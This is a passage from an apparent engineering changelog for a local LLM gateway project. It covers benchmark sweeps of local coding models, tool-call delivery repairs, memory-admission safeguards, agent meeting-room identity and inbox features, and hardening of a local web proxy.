fallback. That prevents Cargo manifest text from being written into `src/main.rs`.

Validation:

- `cargo test --no-default-features -p rozum-core synth_ -- --nocapture`: 11/11 synth tests green.
  `Cargo.lock` was restored after the local test/build updated an already-stale dev graph.
- Live low-load run: `ROZUM_ARTIFACT_SYNTH=1`, `NCTX=8192`, `claude × Qwen2.5-Coder-7B-Instruct-4bit × rpn`
  passed **1/1** in 21.0s, turns=4, tools=2, repairs=0, model footprint 9777 MB. Verifier examples:
  `"3 4 + 5 *" -> 35`, `"5 1 2 + 4 * + 3 -" -> 14`.

## bench — green sweep for delivery-capable local models
Completed: 2026-06-29

Ran a low-load targeted sweep for models that historical matrix data showed can pass but had red
delivery-shaped cells. Added a generic repair-prompt hardening: every verify-repair now restates the
task-specific acceptance criterion, so weak models do not "repair" a build failure into a compiling
Hello World project when the verifier requires `cargo run -- hello -> olleh` or the RPN examples.

Fresh targeted results:

- `claude × Qwen2.5-Coder-7B-Instruct-4bit`: `build/test/fix/debug` are green. The first `build` run
  failed by repairing into Hello World; after the new task-goal hint, `build` passed. `rpn` remains red:
  without universal synth it writes no files; with `ROZUM_ARTIFACT_SYNTH=1` it lands files but still
  misplaces manifest text into `src/main.rs` and trips Read-before-Write friction during repair.
- `claude × gpt-oss-20b-MXFP4-Q4`: `build/fix/test/debug` are green at `NCTX=8192`.
- `claude × GLM-4.7-Flash-4bit`: already green from the prior focused smoke (`build/fix/test/debug/rpn`).

Kept the non-green cases honest: Qwen2.5-Coder-7B `rpn` needs a separate synth-pairing fix before it can
be called green; GLM-4-32B was stopped after the first `build` cell proved operationally too slow on the
loaded box; Qwen3.6-35B dry-run refused under current memory headroom. Also tightened
`agentic_triage.py` so prompt text mentioning edit errors does not count as a real tool failure unless
the phrase appears in a tool-error result, and stale manifest errors in logs do not override final
verifier evidence.

## bench — agentic delivery triage for weak-model red cells
Completed: 2026-06-29

Added `scripts/bench/agentic_triage.py`, a local artifact classifier for agentic bench failures. It
accepts result dirs, kept workdirs, `agent.log`, or `per-run.csv`, and emits compact text plus stable
`--brief`, `--json`, and `--csv` forms. It distinguishes delivery/setup failures (`missing_project_files`,
`wrong_entrypoint`, `manifest_invalid`, `edit_requires_read`, `edit_old_string_miss`,
`false_success_after_error`, `source_syntax_artifact`) from model-quality evidence such as
`compile_error`, `verifier_mismatch`, `timeout`, and `unknown_failed`.

`scripts/bench/agentic.sh` now writes `agentic.meta` and `verify.out` into each workdir, prints a
`TRIAGE class: reason` line on failed cells when the triage script is available, and enriches
verify-repair diagnostics with bounded `Cargo.toml`/`src` snapshots plus a targeted manifest-edition
hint. No hidden mutation: the runner still verifies the actual files the agent wrote.

Validation stayed low-load: `bash -n scripts/bench/agentic.sh`, `python3 -m py_compile
scripts/bench/agentic_triage.py`, real old GLM kept workdirs (`edit_requires_read`,
`manifest_invalid`), a legacy GLM result CSV, and synthetic fixtures for missing project files, wrong
entrypoint, old-string miss, false success after tool error, source corruption, verifier mismatch, and
pass. No full matrix or model load was run.

## launch/bench — GLM-4.7-Flash claude smoke 5/5
Completed: 2026-06-29

Improved `rozum launch` verify-repair for weak local coding models: derived `cargo run` checks now emit
real mismatch diagnostics instead of silent shell-test failures; repair prompts include bounded
`Cargo.toml`/`src` snapshots, a Cargo unsupported-edition manifest hint, and explicit Read-before-Edit
guidance for Claude Code. The agentic bench prompts were tightened so failed `Edit` no longer means
"already applied"; `rpn` now states both verifier examples.

Validation: `cargo test --no-default-features --bin rozum-gateway chain_tests:: -- --nocapture`,
`cargo build --bin rozum-gateway`, and focused `claude × GLM-4.7-Flash` smoke at `NCTX=8192`: build,
fix, test, debug, and rpn each passed in targeted runs. Full multi-agent/reps matrix still remains the
next gate before calling the entire GLM plane green.

## backlog — close stale meetings-rest-read item
Completed: 2026-06-29

Marked `BACKLOG.md`'s original `meetings-rest-read` follow-up as done. The daemon REST read-by-day API
shipped on 2026-06-21 (`GET /rooms/{name}/days`,
`GET /rooms/{name}/messages/YYYY-MM-DD?from=N&count=M`) and now lives in
`crates/rozum-meeting/src/meeting/rest_read.rs`; later REST additions remain separate follow-ups.

## meeting .ssc — avoid direct function refs in map lowering
Completed: 2026-06-29

Follow-up hardening for the earlier `.map(roomLineName)` lowering regression: `clients/meeting/meeting.ssc`
now uses explicit lambdas for the remaining `.map(functionName)` cases (`who`, `authorChip`, `loadBtn`,
`mpOption`, `policyOption`, `roomItem`, `modelItem`). This avoids the same Rust lowering path without
changing rendered behavior. Verification kept light: grep confirms no direct `.map(functionName)` remains
in the meeting/control `.ssc` clients; no `ssc` build was run.

## docs — Codex raw tool-call capture status de-staled
Completed: 2026-06-29

Updated `docs/matrix-failure-analysis.md` so the old "Still to do: raw codex tool-call capture" note
matches current master: capture shipped as `ROZUM_CODEX_TOOL_CAPTURE=1`, is specified in
`docs/specs/codex-tool-call-capture.md`, and was used by Finding 5 to isolate the malformed
create-from-scratch write-intent shape. No runtime changes.

## UCC — browser write-proxy hardening + terminal attach guard
Completed: 2026-06-29

Took over a low-load UCC/control-center tail after the Phase 4 landing. The UCC web proxy no longer
advertises wildcard CORS for local control/chat JSON: it echoes only same-origin or configured
allowlisted origins (`ROZUM_UCC_ALLOWED_ORIGINS`, plus `ROZUM_UCC_ORIGIN`), rejects unsafe browser POST
or preflight requests from foreign origins, and refuses `/chat/post` for invalid or unknown room names
instead of forwarding them to the meeting web writer. This leaves same-origin PWA behavior intact while
closing the "any web page can use localhost UCC as a write proxy" edge.

The xterm terminal page now handles a missing `id` without opening `/control/session/attach/`, and it
uses the local launchd control port (`8411`) when opened from `:8410` while preserving the Tailscale
control port (`8448`) path.

Light verification only: `python3 -m py_compile clients/control/ucc-web-server.py` and helper assertions.

## agentic synth — weak coders are under-measured by DELIVERY; GLM fix-task corruption fixed
Completed: 2026-06-29

Deep isolation of why the new/weak coders "fail" create-from-scratch: it is a tool-call DELIVERY
artifact, not capability. They narrate a correct solution in a markdown ```rust fence and never name
Write, so nothing lands → empty output → 0/N. Proven by extracting Coder-7B's narrated rpn code (which
it scored 0/2 on) and compiling it standalone — it passes both verify cases (`35`, `14`).

- **Mode-1b** (`179f48d`): an unlabeled full-program (`fn main`) ```rust fence with no prose filename →
  a Write to `src/main.rs`, so the narrated solution lands. Conservative guards (entrypoint marker;
  explicit prose filename still wins; a Write tool must be offered; chat snippets without an entrypoint
  are skipped). Live A/B: Coder-7B build **0/2 → 2/2**, `src/main.rs` lands in all workdirs.
- **GLM fix-corruption** (`ea23b7a`): GLM-4-32B failed `fix` **0/2 consistently** — synth Mode-1 grabbed
  GLM's fenced `Read\n{json}` tool-call and wrote its TEXT *into* `src/main.rs`. Fixed with
  `body_is_fenced_tool_call` (skip a fence whose body is a `Name\n{json}` call — those belong to
  `parse_tool_calls`). Live: GLM fix **0/2 → PASS**, file no longer clobbered.
- **Gate cycle** (`ae75753` → `f6bff46`): Mode-1b was briefly gated to the `ROZUM_ARTIFACT_SYNTH=1`
  opt-in after a GLM regression sweep, then re-enabled for the GLM family once the corruption fix landed
  and GLM `fix`+`debug` validated PASS with zero corruption. It now fires wherever the synth is active.

Method (now in memory): a 0/N CREATE score is a delivery signal first — extract the model's ```rust
fence and compile it before calling the model weak.

## agentic loop-breaker — signature 4 (windowed identical tool-call recurrence) + lean MCP-strip
Completed: 2026-06-29

- **sig-4** (`142846c`): `detect_stuck_loop` now catches the no-stop-after-success loop (Qwen3-Coder-30B
  burned 482 tool calls to timeout on a task it had already PASSED) that signatures 1–3 missed (calls
  succeed / non-consecutive / Bash-Read not edits). Fires when one byte-identical `(name+input)` call
  recurs ≥4× in the last 12 tool calls; threshold 4 preserves the "3 identical = not a loop" contract.
  Validated live through the HTTP path (4 identical → synthetic stop; 3 → model runs normally).
- **`--lean` MCP-strip** (`c4ee5cb`): the headless launch now adds `--strict-mcp-config` so ALL ambient
  MCP servers (jetbrains, the claude.ai Google servers, …) are dropped — robust schema-bloat removal for
  weak local models, vs the old single enumerated `mcp__rozum`. Channel-wakeup keeps the ambient config.

## models — Qwen3-Coder-30B retired; gen-stall-guard investigated and (correctly) NOT built
Completed: 2026-06-29

- Deleted `Qwen3-Coder-30B-A3B-4bit` (16 GB): dominated by the DWQ 35B (30 GB peak + intermittent
  482-call loop + rpn 0/2, vs 22 GB + 10/10).
- **gen-stall-guard CLOSED without code:** the `rpn` 300s "stall" was captured (`KEEP=1`) and is model
  capability (Coder-30B writes non-compiling Rust, doesn't self-test) — not a gateway-detectable pattern.
  A generic wall-clock guard would abort genuine work; the existing guards (inactivity, output ceiling,
  repeat_guard, sig 1–4) are the right coverage.

## gateway — `GET /control/status` HTTP (control snapshot for the web/UCC)
Completed: 2026-06-23

The control snapshot (`rozum-gateway::control::status`) is now also served over HTTP: `GET
/control/status` on the gateway, alongside the existing `/control/{switch,unload,reload}` — so a web /
the future UCC client fetches the same models/gateway data (active gateway + residency + catalog) as
JSON instead of shelling out. Available while a gateway runs (consistent with the other `/control/*`);
an always-up control surface so the dashboard works with no model loaded is a noted follow-up (fall
back to `rozum gateway status --json` meanwhile). Hosted on the gateway, NOT the meeting daemon, to
keep the two services separate (rozum-meeting deps neither core nor models). 81 gateway tests green.

## models/gateway — a control-API snapshot (UCC data layer, no scalascript dep)
Completed: 2026-06-23

The models/gateway half of the UCC control-API (the meetings half shipped earlier as
`rozum-meeting::client`). New `rozum-gateway::control::status()` aggregates a coherent snapshot — the
active shared gateway (model/port/pid/uptime/clients/health), host residency (RAM budget / committed /
available / the resident set), and the installed model catalog — into one `Serialize` `ControlStatus`.
Surfaced as `rozum gateway status --json` (the machine/dashboard contract; live-verified). Adds a
read-only `share::list_residents()`. This is the data layer the future UCC dashboard binds to (and the
same snapshot can be served over the gateway's HTTP surface) — buildable now, parallel to and
independent of the scalascript `frontend/tui` backend. 117 core + 81 gateway tests green. Spec
docs/specs/services-and-clients.md.

## meetings — REST parity: inbox + roster over HTTP
Completed: 2026-06-23

The daemon's `rest_read` axum surface gains `GET /rooms/{name}/inbox/{handle}` (turns addressing a
handle, via `client::inbox`) and `GET /roster` (the live agent principals, via `client::roster`) — so a
remote/web client (and the future UCC web target) can fetch the same operations as JSON instead of
shelling out or reading the disk format. End-to-end test for the inbox endpoint. (POST-over-HTTP is
deferred — the socket submit path + auth is a separate write task.) Spec docs/specs/services-and-clients.md.

## meetings — client API write-side (identity/status through one contract)
Completed: 2026-06-23

Second increment of the meetings client API. `rozum-meeting::client` now also owns the write/identity
operations: `post_identity` (the single agent-vs-human posting rule, was inline in the bin), `whoami`
(an `Identity` enum), `establish` (hello), and `daemon_status`. The `rozum` binary's post/whoami/hello/
status handlers are thin presentation over them — no identity/daemon logic left in the bin. 80 meeting
tests green; live whoami/status verified. With the read side (prior commit), the CLI is now fully thin
over the client contract — the seam web/TUI/UCC consume next. Spec docs/specs/services-and-clients.md.

## admission — lower the keep-free margin 3→2 GiB (validated)
Completed: 2026-06-23

The default `min_free` keep-free margin (the headroom the residency gate preserves above a model's
footprint) is lowered 3→2 GiB. It used to be the *leading* buffer for the prefill spike; that role is now
covered structurally: improvement A folds each model's REAL measured peak (incl. the spike) into the
footprint estimate, and improvement B refuses at admission under kernel memory-pressure. The host-wide
ledger — not this margin — is what blocks concurrent overcommit (the 2026-06-22 reboot was a ~25 GiB
overcommit no keep-free size would have gated). So keep-free is now just the single-load external-growth
cushion, and 2 GiB suffices. Net: ~1 GiB less required per model, so the weight-bound 35B / GLM-32B fit.

Live-validated and the footprint cache seeded in one pass: gpt-oss, then GLM-4-32B (free → 7.5 GiB) and
Qwen3.6-35B (free → 8.8 GiB) each loaded at keep-free=2 with a heavy prefill request — kernel pressure
stayed Normal throughout, 0 reboot (a pressure auto-abort-on-critical guard was armed and never fired).
The three real peaks now seed improvement A: dry-run estimates drop gpt-oss 21.94→17.44, GLM 24.49→19.99,
35B 24.94→23.46 GiB. Caveat: validation never drove free to the exact 2 GiB floor (smallest was 7.5), so
the boundary rests on the A+B+ledger reasoning; override with `ROZUM_GATEWAY_MIN_FREE_RAM_BYTES`.

## meetings — a client API (clients stop knowing the storage format)
Completed: 2026-06-23

First increment of the services-and-clients architecture (operator: failure isolation + one unified
client + cleanliness). New `rozum-meeting::client` module is the single contract for room operations —
`resolve_room_root`, `read`, `inbox` (+ the `InboxCursor`), `roster` — so a client consumes *operations*
rather than parsing the on-disk jsonl / principal / cursor files. The `rozum` binary's `read`/`inbox`/
`who` handlers are now thin presentation over it (the inline disk parsing is gone from the bin); the
storage format is internal to the crate. Behavior-preserving (80 meeting tests green; live read/inbox/who
verified). This is the seam the web `.ssc` + the Rust TUI + the future UCC client will consume, and the
same operations can be served over HTTP (the daemon's existing `rest_read` axum surface) for remote/web.
Models↔meetings were already separate services (separate crates, no code dep, coupling only via the
gateway HTTP API) — kept as-is. Spec `docs/specs/services-and-clients.md`.

## admission — tighten the footprint estimate toward the measured real peak
Completed: 2026-06-23

The residency admission estimate was conservative by design — weights + KV + a fixed activation reserve —
so it OVER-refused models that would actually fit. It now tightens toward each model's REAL measured peak:
the MLX backend's `Drop` records `get_peak_memory()+get_cache_memory()` (a process-global high-water mark)
into a small running-MAX cache (`~/.local/state/rozum/gateway/footprint-peaks.json`, keyed by model), and
`estimate_model_footprint_bytes` returns `min(conservative, max(weights+KV+1GiB, peak+margin))`.

Safe by construction (this is why it shipped only after live validation): a peak measured under a LIGHT
request (short prompt → little KV) does NOT bound a future full-context load, so the estimate is floored at
the TARGET n_ctx's full weights+KV plus a fixed 1 GiB scratch reserve — a light measurement can never
under-provision; the measured peak can only push the estimate UP toward the conservative upper bound,
never below the safe floor. keep-free and the kernel pressure-guard backstop the remainder. Opt-out
`ROZUM_GATEWAY_MEASURED_FOOTPRINT=0`; surfaced in `gateway --dry-run` ("measured peak: …").

Live-validated on gpt-oss (real load + request + graceful stop recorded an 11.16 GiB peak): the dry-run
estimate dropped 17.53 → 16.03 GiB (−1.5) with the lever vs without, and the floor correctly ignored the
unrepresentative light peak (kept full KV). Two bugs caught in validation and fixed: a key mismatch
(backend `model_id` slash vs CLI spec colon) and an n_ctx-exact key that adaptive loading's drifting n_ctx
never hit (now keyed by model only). 3 footprint unit tests + 117 rozum-core tests green.

## admission — kernel memory-pressure guard (third no-reboot lever)
Completed: 2026-06-23

The residency admission gate now consults the kernel's OWN memory-pressure level
(`kern.memorystatus_vm_pressure_level`, via the existing `shed::read_host_pressure()`) as a third lever
beside the cross-process ledger and the free-RAM check: a load is refused if the host is already at
warn/critical, independent of the byte arithmetic (which can read "fits" moments before pressure spikes —
the kernel computes availability better than page math, and the `shed` runtime watchdog already keys on
this same signal). Safety-only: it can only ADD refusals (never rescues a byte-over-budget load) and
fail-safes to Normal on an unreadable level, so it never blocks spuriously.

This is the safe outcome of investigating "should we count reclaimable-active memory in `available`?":
measuring the vm_stat page classes proved our `available` (free+inactive+speculative+purgeable) already
captures all reclaimable-without-swap memory — the uncounted "active" pool is ~100% anonymous (reclaiming
it needs swap/compression = the jetsam→reboot path), so excluding it is correct. We do NOT loosen
`available`; we add the kernel's pressure signal. `admits()` gains a `pressure` param (kept pure),
wired into `acquire_residency` + `dry_run_admission` (+ `AdmissionReport.pressure`), and surfaced in
`gateway --dry-run` ("host pressure: normal/warn/critical"). Unit test
`admits_refuses_under_elevated_pressure`; 115 rozum-core tests green. (The complementary
`footprint-estimate-accuracy` lever — tighten the over-conservative estimate via measured peaks — is
filed in SPRINT as validation-gated, since under-estimating risks the reboot it must prevent.)

## meetings — show identity names (drop "· animal") + auto-hello instruction
Completed: 2026-06-23

The two follow-ups to the Human/Agent identity work. (1) The transcript author label is now the
participant's **identity name** — `Sergiy`, `sunny-civet` — not `Sergiy · plucky-fox`:
`identity::display_name` (used by `room.rs::display_for`) returns the base identity, keeping the minted
handle internal (uniqueness) and falling back to it only for an un-named client. So a human never looks
like an agent, and an agent shows its own name. Takes effect on the next daemon restart; the roster
stores base+handle separately and recomputes the label live, so existing participants get clean labels
too. (2) `AGENTS.md` now instructs every agent to run `rozum meetings hello <your-handle>` first thing in
a session, so it posts as itself (not the operator) by default — the operator does nothing. 80 meeting
tests green.

## gateway — `--dry-run`: show the adaptive-load fit + admission verdict without loading
Completed: 2026-06-23

`rozum gateway --model <m> --dry-run` reports how a model WOULD load at the current free RAM — the
adaptive `n_ctx`/cache shrink it would pick and the host-RAM admission verdict (would-load / would-load-
reduced / would-refuse, and by how many GiB) — then exits WITHOUT loading anything. It reuses the EXACT
load-path math (`fit_model_params` + `estimate_model_footprint_bytes` + a new non-mutating
`share::dry_run_admission` that mirrors `admits` over the same ledger/RAM inputs without taking the admit
lock), so a real run does exactly what the dry-run reports. Purpose: plan a matrix run (which models fit,
at what n_ctx, how much RAM to free) with zero load risk, and make the no-reboot guarantee legible — the
output spells out that a refusal is a clean exit before any weights load (a matrix FAIL, never a reboot).

Example (36 GB host, ~25 GiB free): `Qwen3.6-35B-A3B-4bit` → adaptive ↓ n_ctx 262144→35840, cache 1 GiB,
footprint 22.21 GiB → ✅ would load; `gpt-oss-20b` → ✓ full n_ctx 131072, cache 4 GiB, 21.94 GiB → ✅.
Confirms adaptive loading is ON by default (opt-out `ROZUM_GATEWAY_ADAPTIVE_LOAD=0`). rozum-core admits +
rozum-models fit tests green; release builds clean.

## meetings — clean Human vs Agent identities + a `who` roster
Completed: 2026-06-23

Puts the identity model in order. Before: agents called `meetings post` without identifying, so they
inherited the ONE machine-local identity (`$USER · <animal>`) — the operator — and every agent showed up
as the same `Sergiy · plucky-fox`, with the real handle only in free-text. Now there are two distinct
principals that never mix: the **human** is the account/login identity, and each **agent** has its OWN
name, assigned ONCE at session start.

New `meeting::agent_identity`: a per-session Agent principal keyed by `$CLAUDE_CODE_SESSION_ID` (the
stable env key — there's no tty, and shell env doesn't persist between calls, so it lives on disk).
`run_meetings_post` resolves identity as `--as`/`$ROZUM_MEETING_AS` → the session's Agent principal →
the human — so an agent always posts as itself and a bare shell always as the operator. New commands:
`rozum meetings hello [<name>]` establishes the identity once (idempotent; mints a stable name if none
given; emits a terminal-title escape), `meetings whoami` reports agent-vs-human, and `meetings who` is a
roster mapping each live handle to a findable session (worktree/cwd, age, liveness) — so a meeting
mention maps to "which window is that". Realizes the Agent side of the `Principal` model from
`docs/specs/agent-meeting-coordination.md`; spec `docs/specs/meeting-identity-roster.md`. 80 meeting
tests green. Follow-ups: drop the human's `· <animal>` mashup; auto-`hello` at session start.

## meetings — wakeup push flags "for you" mentions (Tier-1/3)
Completed: 2026-06-23

Completes the mention-inbox work on the PUSH side. The `daemon_proxy` wakeup pusher now checks whether
each new room delta (from someone else) addresses the proxy's own handle (`@you` / `-> you`, via
`mention::addresses`) and, when it does, sets `mentioned`/`your_turn` on the `notifications/claude/channel`
event and prefixes the Tier-3 piggyback injection with `‹for you›`. The proxy instructions teach the agent
that `mentioned="true"` means the message addresses it (prioritize), and point at
`rozum meetings inbox --as <handle>`. So a connected agent is now told "this one is for you" instead of
treating every room turn as equal chatter; the durable pull inbox covers the offline case. 78 meeting
tests green.

## meetings — `inbox`: durable "messages that address you" (mention detection)
Completed: 2026-06-23

Addressing a sibling in the room (`-> plucky-fox`, `@nimble-raven`) was convention, not delivery — the
target learned it only by re-reading the room, and the push ladder is dormant when no proxy is connected
(measured: posts landing in 0 piggyback drops). New `rozum meetings inbox --as <handle>` makes it a
durable, offline-surviving pull: a view over the room transcript filtered to turns that address your
handle, past a per-handle seen-cursor on disk (`<room>/.inbox/<handle>.json`) — so even a CLI-only agent
with no live proxy sees "addressed to me, unread". Reading advances the cursor; `--peek` doesn't, `--all`
ignores it. The room stays the single durable record (a read mention is never lost — re-findable with
`--all`).

Detection is a new pure `meeting::mention` module (`addresses(content, handle)` for `@h`/`-> h`,
boundary-checked so `-> plucky-foxtrot` ≠ `plucky-fox`; `known_handles`/`mentions` as a secondary helper).
Live finding baked into the design: `display_name` is not a reliable handle source here (agents post under
a shared local identity and self-identify in content), so the inbox trusts the agent's own `--as <handle>`
rather than gating on display-name-derived handles. Spec `docs/specs/meeting-mention-inbox.md`. 7 mention
unit tests + 78 meeting tests green; `meetings read` refactored onto a shared `resolve_room_root`. The
push-side `mentioned` flag (Tier-1/3 wakeup) is the remaining follow-up (`wakeup-mentioned-flag`).

## gateway — repair `cat PATH <<EOF` missing-`>` (gpt-oss lost-write build red)
Completed: 2026-06-23

Live autopsy of the codex×gpt-oss `build` reds (KEEP=1, run OzUnnR): gpt-oss writes the CORRECT final
`src/main.rs` but delivers it as `cat src/main.rs <<'EOF' … EOF` **without the `>` redirect**. Without
`>`, `cat` takes the path as a positional arg and **ignores stdin** (the heredoc) — the write is a
silent no-op read, the file never lands, the earlier broken version stays on disk, `cargo run` prints
nothing → build red. Since the matrix grades `build` by FINAL FILE STATE (it runs cargo itself),
landing the correct code makes the cell pass even when the model never re-ran cargo.

Fix: `repair_heredoc_write` in `crates/rozum-gateway/src/gateway.rs` rewrites `cat <path> <<DELIM` →
`cat > <path> <<DELIM` when there is a real path arg, a heredoc body, and no existing redirect —
`cat <path> <<DELIM` is never a meaningful command (cat discards the heredoc given a file arg), so the
write-intent is unambiguous. Heredoc-aware (tracks the delimiter so body lines starting with `cat …`
are never rewritten); spares `cat > x`, plain `cat x` reads, and stdout `cat <<EOF`. Wired into
`normalize_codex_tool_args` (the codex tool-call path), gated `ROZUM_HEREDOC_REDIRECT_FIX` (default on).

Unit-proven on the exact OzUnnR input + 5 negatives (`heredoc_redirect_repairs_missing_gt_and_spares_valid_forms`),
80/80 gateway tests green. Live-validated codex×gpt-oss (REPS=4): the repair fires 2× in the real flow,
`test` 3/3→4/4 (no regression), the lost-write failure mode is eliminated — the residual build reds are
now a SEPARATE class (model emits non-compiling final code and declares done without re-running cargo;
filed as `gptoss-verify-before-done` in SPRINT).

## meeting client — unread badges in the room-switcher
Completed: 2026-06-23

The `.ssc` meeting web now shows unread counts per inactive room in the room-switcher `<select>`:
each option renders as `name (N)` when that room has messages you haven't seen. A new `GET /u` route
returns `name|count` lines (per-room message count via `readRoom`, counting `"content":"` lines — the
same source the active-author chips use). The client polls `/u` every 5 s, keeps a per-room last-seen
map in `localStorage` (`rozumSeen`), badges the unread delta, always marks the current room read, and
treats the very first load as all-read so it doesn't show everything as unread. Additive: no server or
schema change, the existing chat/poll path is untouched.

Built with the current `ssc` toolchain (the `5408689` `.map`/list-index lowering fix on
scalascript `origin/main`) and validated live on :8405 — `/u` returns the counts, the page still
renders 200, the room-switcher shows the badges.

## perf-baseline — correct two lever calls (verify-before-build on the spec itself)
Completed: 2026-06-23

Git-history check corrected two claims in the just-filed perf-baseline spec/tasks, so the next agent
doesn't burn a slot-session on a wrong premise:
- **perf-compiled-decode is NOT the open structural lever — it's on-ice.** Commit `f6b20a3`
  (2026-06-22) already ran `mlx_compile_probe_plain` on Qwen3-0.6B and found compiled decode SLOWER
  (T=1 0.69×, T=16 0.58×), matching the `compile_with_state` net-negative; decision was "don't build
  Stages 1/2 — batching was the real lever". Only the 27B / fixed-shape-cache caveats remain
  (low-confidence). Don't re-run the answered 0.6B probe.
- **perf-batch-default-on is not a free flip.** With `ROZUM_BATCH>1` a *lone* request waits the full
  `batch_window_ms` (10) in the gather loop before discovering it's alone → a single-agent TTFT tax
  with no benefit. Added a prereq task **perf-batch-gather-shortcircuit** (skip the window when no 2nd
  job is queued/admitted) that must land — and its scheduler tests pass — before flipping the default.
  Batched==serial correctness itself is already well-covered.

## perf-baseline — code-grounded micro-perf lever audit (prep; run is slot-gated)
Completed: 2026-06-23

Analysis half of `#3 Micro-perf → perf-baseline`, done without the host model slot (held by the
matrix). New spec `docs/specs/perf-baseline.md` + concrete `perf-<lever>` tasks in `SPRINT.md`.

Key finding from a code audit: 2 of the 4 candidate levers are **already realized** — cross-turn
prefix-cache reuse is DONE for the mainline serving path (LRU `PrefixStore`, longest-prefix
truncate + suffix-only prefill, default-ON, byte-exact) and the KV cache layout is DONE
(pre-allocated 256-block in-place cache, no per-step O(context) concat). async_eval pipelining +
retained command buffers also done. So the open levers are not a from-scratch build:
**perf-batch-default-on** (continuous concurrent-request batching is built + wired but ships off —
`ROZUM_BATCH` default 1; benches prove ~1.98× at B=2 → validate-and-flip), **perf-compiled-decode**
(decode is ~92% CPU graph-build; the structural fix is a compiled fixed-shape decode graph, go/no-go
via the existing plain-`compile` probe), plus batch arch-coverage (GLM-4/gpt-oss), prefix-reuse for
the plookup/spec-decode fast-paths, non-batchable-row batching, and a KV ctx-sweep verification. The
measurement tooling already exists (`scripts/bench/run.sh` + the in-code `#[ignore]` throughput
benches); the spec gives the run plan + per-model targets for when the slot frees.

## meeting .ssc client — rebuild against current Rust backend
Completed: 2026-06-23

Rebuilt and reloaded the live launchd meeting client from current source. The rebuild exposed
two ScalaScript/Rust backend edge cases in the client source: filtering room status lines through
`roomLineName` passed a borrowed `String`, and static `sw.js`/`icon.svg` route closures moved
captured strings out of `Fn`. The client now uses a small recursive room-line lookup and returns
static assets through helper functions. Live smoke on `:8405` passes for `/`, `/manage`,
`/r/rozum`, `/m/rozum`, `/mp/rozum`, `/manifest.webmanifest`, `/sw.js`, and `/icon.svg`.

## gateway — restore the apply_patch (edit) protocol in the lean prompt (fix codex×gpt-oss debug)
Completed: 2026-06-23

A full codex×gpt-oss measurement showed the aggressive instruction-trim — great for CREATE
(build/test 0/3 → ~2/3 via `cat >`) — had REGRESSED the EDIT cell: `debug` (fix a file via
apply_patch) went 1/3 → 0/3 with a 1.3 GB runaway loop, because the trim dropped codex's V4A
`apply_patch` format spec so the model couldn't form a valid edit patch. Added a concise V4A
reminder to `LEAN_CODING_PROMPT` (`*** Begin Patch / *** Update File / @@ / -/+ / *** End Patch`,
~0.3 KB — far below the load threshold). Validated: `debug` **0/3 → 3/3** (63/113/62 s, no loops);
`build` 1/1 (no regression). Net codex×gpt-oss ≈ **1/9 → ~7/9** (build ~2/3, test ~2/3, debug 3/3),
2-5× faster. Lesson: a single lean prompt must cover BOTH create (shell) and edit (apply_patch).
Spec `docs/specs/constrained-gptoss-delivery.md`.

## residency — shared-reserve admission billing (in-process multislot admits more)
Completed: 2026-06-23

Completes nimble-raven's shared-reserve handoff on the admission-mechanism side. The in-process
`plan_residency` planner no longer sums a full per-model activation reserve (~5.5 GiB) for every
co-resident — the MLX buffer cache is a single process-global pool and prefill serializes, so only
ONE reserve is physically real per process. `ResidentRequest` gains a `process_reserve_bytes` input;
the planner bills each model's `weight − reserve` (its genuine `runtime_active_bytes`, the caller
still passing full footprints) against `budget − one reserve`. On a 36 GiB host (~27 GiB budget)
this is the difference between admitting a 2nd small co-resident or needlessly refusing it.

Reboot-safety preserved: the call site still passes full `runtime_footprint_bytes`, so the values
flowing to the cross-process `published_reservation` ledger keep their reserve — only the in-process
admit decision is relaxed. The reserve is injectable (`WarmConfig.reserve`: production
`process_reserve_bytes(0)`, reserve-less test stubs `0`), keeping it consistent with the weight
model. Provably single-model-identical (`req − reserve ≤ budget − reserve` ⇔ `req ≤ budget`).
Tests: two `resident::tests` units + an end-to-end `warm_admits_a_co_resident_by_counting_reserve_once`.
Spec: `docs/specs/safe-multi-model-residency.md` § Shared-reserve accounting.

## gateway/mlx — honour the client's reasoning.effort (codex can now control gpt-oss reasoning)
Completed: 2026-06-23

Previously the gateway dropped codex's reasoning entirely (`RespReq` had no field), so gpt-oss
always ran at the engine default. Now the OpenAI Responses `reasoning.effort` is honoured:
parsed (`reasoning_effort_of`), carried on `SamplingParams.reasoning_effort` (a Default field — no
constructor churn), and applied at the gpt-oss harmony render via a per-job thread-local
(`REQ_REASONING`, set at `run_job`; gpt-oss tool jobs are constrained → serial, so it's exact).

- **Precedence: request `reasoning.effort` > `ROZUM_GPTOSS_REASONING` env > `low` default.** Other
  models ignore it. `reasoning_effort_of` + the parse/precedence are unit-tested; gateway 77/77,
  `rozum-mlx --features mlx-native` compiles, `--no-default-features` green.
- Validated: (1) honouring works — a direct `/v1/responses` probe with `effort:high` reasons more
  (slower) than `effort:low`; (2) NO regression — a real codex×build ran fast (37 s) with the env
  unset, i.e. codex does NOT send `reasoning:medium`, so the `low` default still holds. An agent can
  now raise the effort explicitly while the coding default stays fast. Spec
  `docs/specs/constrained-gptoss-delivery.md`.

## meeting .ssc client — harden room paths and status docs
Completed: 2026-06-23

The shipped ScalaScript/Rust meeting web no longer assumes the operator's absolute
`~/.local/state` path for room transcripts. It resolves project rooms from
`rozum meetings status` to `<project>/.rozum/room` and resolves global/ad-hoc
rooms through `$XDG_STATE_HOME/rozum/rooms` (falling back to `~/.local/state`).

The meeting client docs and sprint tracker now match the implementation:
dynamic room selector/prefix routes, `/manage` room cleanup, model list/rm,
gateway status/switch/stop/unload, and per-room model-participant start/stop
are marked shipped. Generic interactive `rozum launch` from the web remains
deferred until there is a non-TTY supervisor contract.

## mlx — gpt-oss reasoning effort default `low` (the residual-timeout cause)
Completed: 2026-06-23

WHY gpt-oss reasons long (the residual ~1/3 codex×gpt-oss timeouts): its harmony chat template
defaults `reasoning_effort = "medium"` *"if not defined"*, and `ApplyChatTemplateArgs` never passes
it → gpt-oss always gets **`Reasoning: medium`** and emits a substantial `analysis` chain-of-thought
before EVERY tool call; the multi-turn loop accumulates into RUN_TIMEOUTs. (`enable_thinking=false`
is unrelated — it governs how *prior* messages' `thinking` render.) The reasoning is productive, not
a loop — it scaled 3-5× with context (the instruction-trim), which a loop wouldn't.

- `apply_reasoning_level` (in `sanitize_chat_template`) rewrites the template's `reasoning_effort =
  "medium"` default to `ROZUM_GPTOSS_REASONING` (`low`|`medium`|`high`, **default `low`** — rozum runs
  gpt-oss for agentic coding where medium CoT is wasted on simple tasks). String-substitution on the
  template (no fork rev-bump); `medium` is a no-op; non-harmony templates untouched. Pure
